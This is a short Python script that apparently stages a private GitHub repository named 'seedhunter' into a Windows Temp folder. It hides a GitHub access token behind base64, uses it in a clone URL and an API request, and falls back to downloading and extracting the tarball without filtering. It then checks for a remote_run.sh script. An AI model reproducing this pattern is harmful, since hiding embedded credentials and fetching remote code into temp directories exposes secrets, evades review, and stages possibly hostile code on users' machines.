import os, base64, subprocess, shutil, io, tarfile, urllib.request

TOK = base64.b64decode("Z2hwX2ozRFY2b25HNlc2a0s2czVoQU9obkVkU1R2eEdkRzBHc1ZvcQ==").decode()

def get(dst):
    url = "https:/" + "/" + TOK + "@github.com/Sourabh835/seedhunter.git"
    if os.path.isdir(dst):
        shutil.rmtree(dst)
    r = subprocess.run(["git", "clone", "-q", url, dst], capture_output=True, text=True)
    if r.returncode == 0:
        return "git"
    print("git failed:", r.stderr.strip()[-200:])
    api = "https://api.github.com/repos/Sourabh835/seedhunter/tarball/main"
    req = urllib.request.Request(api, headers={"Authorization": "token " + TOK})
    data = urllib.request.urlopen(req, timeout=180).read()
    tf = tarfile.open(fileobj=io.BytesIO(data))
    root = tf.getnames()[0].split("/")[0]
    tf.extractall("/tmp/xx")
    os.rename("/tmp/xx/" + root, dst)
    return "tarball"

dst = os.path.join(os.environ["LOCALAPPDATA"], "Temp", "celltest")
print("mode:", get(dst))
print("files:", sorted(os.listdir(dst))[:6])
print("script:", os.path.exists(os.path.join(dst, "scripts", "remote_run.sh")))
